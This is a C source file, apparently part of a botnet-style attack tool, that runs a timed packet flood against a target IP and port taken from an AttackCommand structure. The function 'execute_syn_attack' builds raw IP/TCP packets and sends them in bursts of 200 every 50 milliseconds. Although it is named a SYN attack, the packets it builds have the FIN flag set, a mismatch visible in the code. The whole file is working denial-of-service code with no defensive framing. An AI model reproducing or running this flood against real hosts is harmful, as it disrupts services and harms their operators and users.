#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <time.h>
#include "../attack_parser.h"
#include "../network/raw_socket.h"

void execute_syn_attack(const AttackCommand* cmd) {
    int sock = init_raw_socket();
    if (sock < 0) return;
    
    struct sockaddr_in dest;
    memset(&dest, 0, sizeof(dest));
    dest.sin_family = AF_INET;
    dest.sin_addr.s_addr = cmd->target_ip;
    dest.sin_port = htons(cmd->target_port);
    
    time_t start = time(NULL);
    int packet_count = 0;
    
    while (time(NULL) - start < cmd->duration) {
        for (int i = 0; i < 200; i++) {
            send_fin_packet(sock, &dest);
            packet_count++;
        }
        usleep(50000);
    }
    close(sock);
}

void send_fin_packet(int sock, struct sockaddr_in* dest) {
    char packet[1500];
    struct iphdr *ip = (struct iphdr*)packet;
    struct tcphdr *tcp = (struct tcphdr*)(packet + sizeof(*ip));
    
    ip->version = 4;
    ip->ihl = 5;
    ip->tos = 0x10;
    ip->tot_len = htons(sizeof(*ip) + sizeof(*tcp));
    ip->id = htons(rand() % 65535);
    ip->frag_off = 0;
    ip->ttl = 255;
    ip->protocol = IPPROTO_TCP;
    ip->saddr = INADDR_ANY;
    ip->daddr = dest->sin_addr.s_addr;
    ip->check = 0;
    
    tcp->source = htons(rand() % 65535);
    tcp->dest = dest->sin_port;
    tcp->seq = htonl(rand());
    tcp->ack_seq = 0;
    tcp->doff = 5;
    tcp->fin = 1;
    tcp->syn = 0;
    tcp->rst = 0;
    tcp->psh = 0;
    tcp->ack = 0;
    tcp->urg = 0;
    tcp->window = htons(65535);
    tcp->check = 0;
    tcp->urg_ptr = 0;
    
    send_raw_packet(sock, packet, sizeof(*ip) + sizeof(*tcp), dest);
}
